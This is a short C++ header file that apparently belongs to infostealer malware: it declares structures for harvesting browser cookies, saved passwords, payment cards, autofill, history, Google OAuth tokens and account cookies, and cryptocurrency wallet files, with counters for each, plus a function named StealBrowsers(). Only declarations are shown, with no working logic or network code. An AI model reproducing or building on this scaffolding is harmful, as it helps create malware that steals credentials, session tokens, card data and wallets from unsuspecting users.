#pragma once
#include <string>
#include <vector>

struct BrowserFile {
    std::string name;
    std::string data;
};

struct BrowserData {
    std::string name;
    std::string cookies;
    std::string passwords;
    std::string cards;
    std::string autofill;
    std::string history;
    std::string downloads;
    std::string bookmarks;
    std::string google_oauth;
    std::string google_accounts;
    std::string google_cookies;
    std::string google_ckflags;
    std::vector<BrowserFile> wallets;
    long npw = 0;
    long nck = 0;
    long nskip = 0;
    long ncard = 0;
    long nhist = 0;
    long nauto = 0;
    long ndl = 0;
    long nbm = 0;
    long ngoogle = 0;
    long ngoogle_acc = 0;
    long ngoogle_ck = 0;
};

struct BrowserOut {
    std::string summary;
    std::vector<BrowserData> items;
    long npw = 0;
    long nck = 0;
    long nskip = 0;
    long ncard = 0;
    long nhist = 0;
    long nauto = 0;
    long ndl = 0;
    long nbm = 0;
    long ngoogle = 0;
    long ngoogle_acc = 0;
    long ngoogle_ck = 0;
    int nbrowsers = 0;
};

BrowserOut StealBrowsers();
